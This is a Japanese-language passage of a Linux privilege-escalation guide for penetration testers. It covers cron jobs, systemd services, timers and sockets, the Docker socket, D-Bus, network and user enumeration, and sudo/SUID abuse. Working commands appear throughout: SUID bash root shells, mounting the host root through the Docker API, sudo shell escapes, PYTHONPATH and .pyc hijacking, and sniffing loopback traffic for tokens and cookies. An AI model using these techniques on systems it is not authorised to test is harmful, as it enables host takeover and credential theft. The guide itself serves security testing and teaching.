### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>頻繁に実行されるcronジョブ

プロセスを監視して、1分、2分、または5分ごとに実行されるプロセスを探せます。それを利用して権限を昇格できるかもしれません。

たとえば、**1分間、0.1秒ごとに監視し**、**実行回数の少ないコマンド順に並べ**、実行回数が最も多いコマンドを削除するには、次のようにします。

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**また、** [**pspy**](https://github.com/DominicBreuker/pspy/releases)も使用できます（起動するすべてのプロセスを監視して一覧表示します）。

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>攻撃者が設定したモードビットを保持する root バックアップ（pg_basebackup）

root 所有の cron が、書き込み可能なデータベースディレクトリに対して `pg_basebackup`（または再帰的コピー）を実行している場合、**SUID/SGID バイナリ**を配置できます。これがバックアップ先に同じモードビットのまま **root:root** として再コピーされます。<sup>[[26]](#references)</sup>

（低権限の DB ユーザーとしての）典型的な発見手順：
- `pspy` を使い、`/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/` のようなものを毎分呼び出す root の cron を見つけます。
- ソースのクラスター（例：`/var/lib/postgresql/14/main`）が自分にとって書き込み可能であり、ジョブの実行後に宛先（`/opt/backups/current`）が root 所有になることを確認します。

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

これは、`pg_basebackup` がクラスターのコピー時にファイルのモードビットを保持するためです。root が実行すると、コピー先のファイルは**root 所有権と攻撃者が選んだ SUID/SGID**を引き継ぎます。アクセス権を保持して実行可能な場所に書き込む、同様の特権バックアップ／コピー処理はどれも脆弱です。

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>見えない cron ジョブ

コメントの後ろに**キャリッジリターンを置く**（改行文字なし）ことで cron ジョブを作成でき、そのジョブは正常に動作します。例（キャリッジリターン文字に注目）：

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

この種の隠されたエントリを検出するには、制御文字を表示できるツールで cron ファイルを調べます：

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>サービス

### <span class="translation-source-anchor" id="writable-service-files"></span>書き込み可能な _.service_ ファイル

任意の `.service` ファイルに書き込めるか確認してください。書き込める場合は、サービスが**起動**したときにあなたの**バックドアを** **実行する**ように**変更できます**、サービスの**再起動時**または**停止時**にも実行できます（マシンが再起動するまで待つ必要があるかもしれません）。\
たとえば、**`ExecStart=/tmp/script.sh`** を使って、.service ファイル内にバックドアを作成します

### <span class="translation-source-anchor" id="writable-service-binaries"></span>書き込み可能なサービスバイナリ

サービスによって実行されるバイナリに**書き込み権限がある**場合、それらをバックドアに置き換えられることに注意してください。サービスが再実行されると、バックドアが実行されます。

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd の PATH - 相対パス

**systemd** が使用する PATH は次のコマンドで確認できます：

```bash
systemctl show-environment
```

PATH 内のいずれかのフォルダーに**書き込み**できる場合、**権限昇格**できる可能性があります。次のようなサービス設定ファイルで**使用されている相対パス**を探してください：

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

書き込み可能な systemd PATH フォルダー内に、相対パスで指定されたバイナリと**同じ名前の** **実行可能ファイル**を作成します。サービスに脆弱なアクション（**開始**、**停止**、**再読み込み**）を実行させると、**バックドアが実行されます**（通常、非特権ユーザーはサービスを開始／停止できませんが、`sudo -l`を使えるか確認してください）。

**`man systemd.service`でサービスについて詳しく確認できます。**

## <span class="translation-source-anchor" id="timers"></span>**タイマー**

**タイマー**は、名前が`**.timer**`で終わる systemd ユニットファイルで、`**.service**`ファイルやイベントを制御します。**タイマー**は cron の代替として使用できます。カレンダー時刻イベントと単調時刻イベントを標準でサポートし、非同期に実行できます。

次のコマンドでタイマーをすべて列挙できます:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>書き込み可能なタイマー

タイマーを変更できる場合、systemd.unit の既存のユニット（`.service` や `.target` など）を実行させることができます

```bash
Unit=backdoor.service
```

ドキュメントでは、Unit について次のように説明されています:

> このタイマーの期限が切れたときにアクティブ化するユニットです。引数には、サフィックスが「.timer」ではないユニット名を指定します。指定しない場合、この値はタイマーユニットと同じ名前（サフィックスを除く）のサービスにデフォルト設定されます。（上記を参照。）アクティブ化されるユニット名とタイマーユニット名は、サフィックスを除いて同じにすることが推奨されます。

したがって、この権限を悪用するには、次のことが必要です:

- 書き込み可能なバイナリを**実行している** systemd ユニット（`.service` など）を見つける
- 相対パスを**実行している** systemd ユニットを見つけ、その実行ファイルになりすますために、**systemd PATH** に対する**書き込み権限**を持っている

**`man systemd.timer` でタイマーの詳細をご覧ください。**

### <span class="translation-source-anchor" id="enabling-timer"></span>**タイマーを有効にする**

タイマーを有効にするには、root 権限で次を実行する必要があります:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

**タイマー**は、`/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`にシンボリックリンクを作成することで**有効化**される点に注意してください

## <span class="translation-source-anchor" id="sockets"></span>ソケット

Unix ドメインソケット（UDS）を使うと、クライアントサーバーモデルにおいて、同一または異なるマシン上の**プロセス間通信**が可能になります。コンピューター間通信には標準の Unix 記述子ファイルを使用し、`.socket` ファイルで設定します。<sup>[[14]](#references)</sup>

ソケットは `.socket` ファイルを使って設定できます。

**`man systemd.socket` でソケットの詳細をご覧ください。** このファイルでは、次のような興味深いパラメーターを設定できます:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: これらのオプションはそれぞれ異なりますが、要約すると、ソケットが**どこで待ち受けるかを示します**（AF_UNIX ソケットファイルのパス、待ち受ける IPv4/6 アドレスやポート番号など）。
- `Accept`: 真偽値を指定します。**true** の場合、着信接続ごとに**サービスインスタンスが起動され**、接続ソケットのみがそのインスタンスに渡されます。**false** の場合、待ち受けソケット自体がすべて**起動されたサービスユニットに渡され**、すべての接続に対してサービスユニットは1つだけ起動されます。この値は、単一のサービスユニットがすべての着信トラフィックを無条件に処理するデータグラムソケットおよび FIFO では無視されます。デフォルトは**false**です。パフォーマンス上の理由から、新しいデーモンは `Accept=no` に適した方法でのみ作成することが推奨されます。
- `ExecStartPre`、`ExecStartPost`: 1つ以上のコマンドラインを指定します。これらは、待ち受け**ソケット**/FIFO がそれぞれ**作成**され、バインドされる**前**または**後**に実行されます。コマンドラインの最初のトークンには絶対ファイル名を指定し、その後にプロセスの引数を続ける必要があります。
- `ExecStopPre`、`ExecStopPost`：追加の**コマンド**で、待ち受け用ソケットが**閉じられる前に実行される**か、**閉じられた後に** **ソケット**/FIFO はそれぞれ**閉じられ**、削除されます。
- `Service`：**着信トラフィック**に対して**有効化する** **サービス**ユニット名を指定します。この設定は Accept=no のソケットでのみ使用できます。既定では、ソケットと同じ名前（サフィックスは置き換えられます）のサービスが指定されます。ほとんどの場合、このオプションを使う必要はありません。

### <span class="translation-source-anchor" id="writable-socket-files"></span>書き込み可能な .socket ファイル

**書き込み可能な** `.socket`ファイルを見つけた場合は、`[Socket]`セクションの先頭に、次のような行を**追加**できます。`ExecStartPre=/home/kali/sys/backdoor`こうすると、ソケットが作成される前にバックドアが実行されます。そのため、**おそらくマシンが再起動されるまで待つ必要があります。**\
_バックドアが実行されるには、システムがそのソケットファイル設定を使用している必要があることに注意してください_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>ソケットのアクティベーション + 書き込み可能なユニットパス（存在しないサービスを作成）

影響の大きい、もう一つの設定ミスは次のとおりです。

- `Accept=no`のソケットユニットと`Service=<name>.service`
- 参照先のサービスユニットが存在しない
- 攻撃者が`/etc/systemd/system`（または他のユニット検索パス）に書き込める

その場合、攻撃者は`<name>.service`を作成し、ソケットにトラフィックを送って、systemd に新しいサービスを root 権限で読み込ませて実行させることができます。

簡単な流れ：

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>書き込み可能なソケット

**書き込み可能なソケットを見つけた**場合（_ここで言うソケットは Unix ソケットであり、設定用の`.socket`ファイルではありません_）、そのソケットと**通信できる**ため、脆弱性を悪用できる可能性があります。

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unix ソケットを列挙する

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>生の接続

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**悪用例：**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTP ソケット

HTTP リクエストを**リッスンしているソケット**がある場合もあります（_.socket ファイルではなく、Unix ソケットとして機能するファイルについて説明しています_）。次のコマンドで確認できます。

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

ソケットが HTTP リクエストに**応答する**場合、そのソケットと**通信**して、脆弱性を**悪用できる**可能性があります。

### <span class="translation-source-anchor" id="writable-docker-socket"></span>書き込み可能な Docker ソケット

通常`/var/run/docker.sock`にある Docker ソケットは、適切に保護すべき重要なファイルです。デフォルトでは、`root`ユーザーと`docker`グループのメンバーに書き込み権限があります。このソケットへの書き込み権限があると、権限昇格につながるおそれがあります。ここでは、その方法とDocker CLIが使えない場合の代替手段について説明します。

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Docker CLIによる権限昇格**

Dockerソケットへの書き込み権限がある場合、次のコマンドを使って権限を昇格できます。<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

これらのコマンドを使うと、ホストのファイルシステムにルートレベルでアクセスできるコンテナを実行できます。

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Docker APIを直接使用する**

Docker CLIが利用できない場合でも、Unixソケット経由で生のHTTPを使用すれば、Dockerソケットを悪用できます。最も確実な手順は次のとおりです。

- ホストのルートをバインドマウントした、長時間稼働するヘルパーコンテナを作成する
- それを起動する
- そのヘルパー内に`exec`インスタンスを作成する
- `exec`インスタンスを起動し、API経由で出力を読み取る

**Dockerイメージを一覧表示する**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**ヘルパーコンテナを作成して起動する**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**execインスタンスを作成する**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**execインスタンスを起動して出力を読み取る**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

この方法は通常、`attach`を`socat`や`nc -U`で手動操作しようとするよりも確実です。`/:/host`を指定したヘルパーを作成できれば、追加の`exec`インスタンスを使って`/host/root/...`などのファイルを読み取ったり、`/host/root/.ssh`にSSHキーを追加したり、ホストの起動ファイルを変更したりできます。

### <span class="translation-source-anchor" id="others"></span>その他

**`docker`グループに所属している**ためにDockerソケットへの書き込み権限がある場合、[**権限を昇格する方法はほかにもあります**](../../user-information/interesting-groups-linux-pe/index.html#docker-group)。もし[**Docker APIがポートで待ち受けている**なら、それを侵害できる可能性もあります](../../../network-services-pentesting/2375-pentesting-docker.md#compromising)。

次で、**コンテナから脱出したり、コンテナランタイムを悪用して権限を昇格したりする他の方法**を確認してください：


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd（ctr）による権限昇格

**`ctr`** コマンドを使える場合は、**これを悪用して権限を昇格できる可能性があるため**、次のページを確認してください。


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC**による権限昇格

**`runc`** コマンドを使用できる場合は、**これを悪用して権限を昇格できる可能性がある**ため、次のページをお読みください：


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Busは、アプリケーション間の効率的なやり取りとデータ共有を可能にする、高度な**プロセス間通信（IPC）システム**です。最新のLinuxシステムを念頭に設計されており、さまざまな形式のアプリケーション間通信に対応する堅牢なフレームワークを提供します。<sup>[[16]](#references)</sup>

このシステムは汎用性に優れ、プロセス間のデータ交換を促進する基本的なIPCにも対応しています。その仕組みは、**拡張されたUNIXドメインソケット**を彷彿とさせます。さらに、イベントやシグナルのブロードキャストにも役立ち、システムコンポーネント間のシームレスな連携を促します。たとえば、Bluetoothデーモンから着信を知らせるシグナルを受けると、音楽プレーヤーがミュートになり、ユーザー体験が向上します。また、D-Busはリモートオブジェクトシステムにも対応しており、アプリケーション間のサービス要求やメソッド呼び出しを簡素化し、従来は複雑だった処理を効率化します。

D-Busは**許可／拒否モデル**で動作し、ポリシールールの一致による累積的な効果に基づいて、メッセージ（メソッド呼び出し、シグナルの送信など）の権限を管理します。これらのポリシーはバスとの通信を規定し、その権限を悪用することで権限昇格が可能になる場合があります。

`/etc/dbus-1/system.d/wpa_supplicant.conf`にあるポリシーの例を示します。このポリシーでは、rootユーザーに`fi.w1.wpa_supplicant1`の所有、同サービスへのメッセージ送信、および同サービスからのメッセージ受信を許可しています。

ユーザーまたはグループが指定されていないポリシーはすべてに適用されます。一方、「default」コンテキストのポリシーは、他の特定のポリシーの対象になっていないすべてに適用されます。

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**D-Bus通信の列挙と悪用の方法については、こちらをご覧ください：**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**ネットワーク**

ネットワークを列挙して、マシンがどのような位置づけにあるかを把握するのは、いつでも興味深いものです。

### <span class="translation-source-anchor" id="generic-enumeration"></span>一般的な列挙

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

有効な`/etc/inetd.conf`のエントリでGNU Inetutilsの`telnetd`がroot権限で実行されている場合は、ポートがループバックにのみバインドされている場合でも、設定されたバイナリのバージョンとローカルのリスナーを確認してください。GNU Inetutils 1.9.3から2.7には、クライアントから渡された`USER`が`login -f`に渡される、[Telnet認証のバイパス](https://seclists.org/oss-sec/2026/q1/89)脆弱性（CVE-2026-24061）がありました。プロセス名やバージョン文字列は手がかりにすぎません。公開状態と判断する前に、ベンダーのパッチ適用状況と実際のデーモンを確認してください。詳しくは[Telnetガイド](../../../network-services-pentesting/pentesting-telnet.md)をご覧ください。

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>送信トラフィックのフィルタリングを迅速に切り分ける

ホスト上でコマンドを実行できるのにコールバックが失敗する場合は、DNS、トランスポート、プロキシ、ルートの各フィルタリングをすばやく切り分けてください：

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>開いているポート

マシンにアクセスする前にやり取りできなかったネットワークサービスが、そのマシン上で実行されていないか、必ず確認してください：

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

リスナーをバインド先ごとに分類します：

- `0.0.0.0` / `[::]`：すべてのローカルインターフェースで公開されています。
- `127.0.0.1` / `::1`：ローカル限定（トンネル／ポートフォワーディングに適した候補）。
- 特定の内部 IP（例：`10.x`、`172.16/12`、`192.168.x`、`fe80::`）：通常、内部セグメントからのみ到達可能。

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>ローカル限定サービスのトリアージ手順

ホストを侵害すると、`127.0.0.1` にバインドされたサービスに、初めてシェルからアクセスできるようになることがよくあります。簡単なローカルでの手順は次のとおりです。

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>ネットワークスキャナーとしての LinPEAS（ネットワーク専用モード）

ローカルの権限昇格チェックに加えて、linPEAS はネットワークスキャナーに特化したモードで実行できます。`$PATH` にある利用可能なバイナリ（通常は `fping`、`ping`、`nc`、`ncat`）を使用し、ツールをインストールすることはありません。

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

`-d`、`-p`、または `-i` を `-t` なしで指定すると、linPEAS は純粋なネットワークスキャナーとして動作します（残りの権限昇格チェックはスキップされます）。

### <span class="translation-source-anchor" id="sniffing"></span>スニッフィング

トラフィックをスニッフィングできるか確認してください。可能であれば、認証情報を取得できる場合があります。

```
timeout 1 tcpdump
```

すぐにできる実用的な確認：

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

ループバック（`lo`）は、内部限定の多くのサービスがトークン／Cookie／認証情報をそこで公開するため、侵入後の調査で特に重要です。

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

まずキャプチャし、後で解析する：

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>ユーザー

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>一般的な列挙

自分が**誰**なのか、どのような**権限**があるのか、システム上にどのような**ユーザー**がいるのか、誰が**ログイン**でき、誰が**root 権限**を持つのかを確認します。

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>大きな UID

一部の Linux バージョンには、**UID > INT_MAX** のユーザーが権限昇格できるバグがありました。詳細はこちら：[こちら](https://gitlab.freedesktop.org/polkit/polkit/issues/74)、[こちら](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)と[こちら](https://twitter.com/paragonsec/status/1071152249529884674)。<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
**次のコマンドで悪用します**：**`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>グループ

root 権限を得られる可能性のある**グループに所属しているか**確認します。


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>クリップボード

クリップボード内に興味深い情報がないか確認します（可能な場合）

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>パスワードポリシー

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>既知のパスワード

環境内の**パスワードを知っている場合**は、そのパスワードを使って**各ユーザーとしてログインを試みてください**。

### <span class="translation-source-anchor" id="su-brute"></span>suによるブルートフォース

大量のログを残すことを気にせず、コンピューター上に`su`と`timeout`のバイナリがある場合は、[su-bruteforce](https://github.com/carlospolop/su-bruteforce)を使ってユーザーへのブルートフォースを試せます。\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)も`-a`パラメーターを指定すると、ユーザーへのブルートフォースを試みます。

## <span class="translation-source-anchor" id="writable-path-abuses"></span>書き込み可能なPATHの悪用

### <span class="translation-source-anchor" id="path-1"></span>$PATH

$PATH内のフォルダーに**書き込み可能**であれば、書き込み可能なフォルダー内に**バックドアを作成**し、別のユーザー（理想的にはroot）が実行するコマンド名を付けることで、権限を昇格できる可能性があります。そのコマンドが、$PATH内で書き込み可能なフォルダーよりも前にあるフォルダーから**読み込まれない**ことが条件です。

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDOとSUID

sudoを使ってコマンドを実行できる場合や、コマンドにsuidビットが設定されている場合があります。次の方法で確認してください。

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

**予想外のコマンドで、ファイルの読み取りや書き込み、さらにはコマンドの実行までできることがあります**。<sup>[[8]](#references)</sup>たとえば、次のとおりです。

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

sudoの設定によっては、パスワードを知らなくても、あるユーザーが別のユーザーの権限でコマンドを実行できる場合があります。

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

この例では、ユーザー`demo`は`root`として`vim`を実行できます。rootのディレクトリにSSHキーを追加するか、`sh`を呼び出せば、簡単にシェルを取得できます。

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>sudoスクリプト内の、引用符で囲まれていないBash比較

Bashでは、`[[ "$protected" == $candidate ]]`の右辺はパターンとして扱われます。root権限で実行可能なsudoスクリプトが、呼び出し元によって制御されるファイルから`candidate`を設定する場合、`prefix*`のような値は、保護対象の文字列の先頭部分に一致する可能性があります。その結果、成功時とエラー時の処理経路の違いから、プレフィックスを推測できる場合があります。文字列の完全一致を意図する場合は、右辺を引用符で囲んでください（`[[ "$protected" == "$candidate" ]]`）。引用符で囲まれていない比較が悪用可能と判断する前に、実際のsudo引数、入力データの出所、観察可能な分岐動作を確認してください。このパターンの動作は[GNU Bashマニュアル](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html)で定義されています。

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudoで扱うPrusaSlicerプロジェクトファイル

`prusaslicer`または`prusa-slicer`に対する、root権限を無制限に付与するsudo許可は、呼び出し元がスライス対象の`.3mf`プロジェクトを選択できる場合、検証が必要です。プロジェクトには、Gコードのエクスポート時に実行される後処理スクリプトを含めることができます。細工されたプロジェクトを使うと、PrusaSlicer 2.6.1以前でコマンドを実行できる可能性があります（[CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)）。権限境界に到達できると結論づける前に、実際に適用されるsudoルール、バイナリのバージョンとベンダーのパッチ、プロジェクトの入手元、および該当するエクスポート処理が実行されるかを確認してください。固定されたプロジェクト引数や、有効な`NOEXEC`ポリシーによって結果が変わることがあります。スライサーがインストールされていることが分かっただけでは、権限昇格の経路があるとは言えません。

### SETENV

このディレクティブを使うと、何かを実行する際に**環境変数を設定**できます。

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

この例は**HTBのマシンAdmirerをベースにしており**、rootとしてスクリプトを実行する際に任意のPythonライブラリを読み込ませる**PYTHONPATHハイジャック**に対して**脆弱**でした。

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>sudoで許可されたPythonインポートにおける、書き込み可能な`__pycache__` / `.pyc`のポイズニング

**sudoで実行が許可されたPythonスクリプト**が、パッケージディレクトリに**書き込み可能な`__pycache__`** を含むモジュールをインポートする場合、キャッシュされた`.pyc`を置き換え、次回のインポート時に特権ユーザーとしてコードを実行できる可能性があります。<sup>[[30]](#references)</sup>

- 動作する理由：
  - CPythonはバイトコードキャッシュを`__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup>に保存します。
  - インタープリターは**ヘッダー**（マジックナンバーと、ソースに関連付けられたタイムスタンプ／ハッシュのメタデータ）を検証した後、そのヘッダーの後に格納されたマーシャル形式のコードオブジェクトを実行します。
  - ディレクトリへの書き込み権限があり、キャッシュファイルを**削除して再作成**できる場合、root所有で書き込み不可の`.pyc`でも置き換えられます。
- 典型的なパス：
  - `sudo -l`に、rootとして実行できるPythonスクリプトまたはラッパーが表示される。
  - そのスクリプトが、`/opt/app/`、`/usr/local/lib/...`などからローカルモジュールをインポートする。
  - インポートされるモジュールの`__pycache__`ディレクトリに、自分のユーザーまたは全ユーザーが書き込める。

簡単な列挙：

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

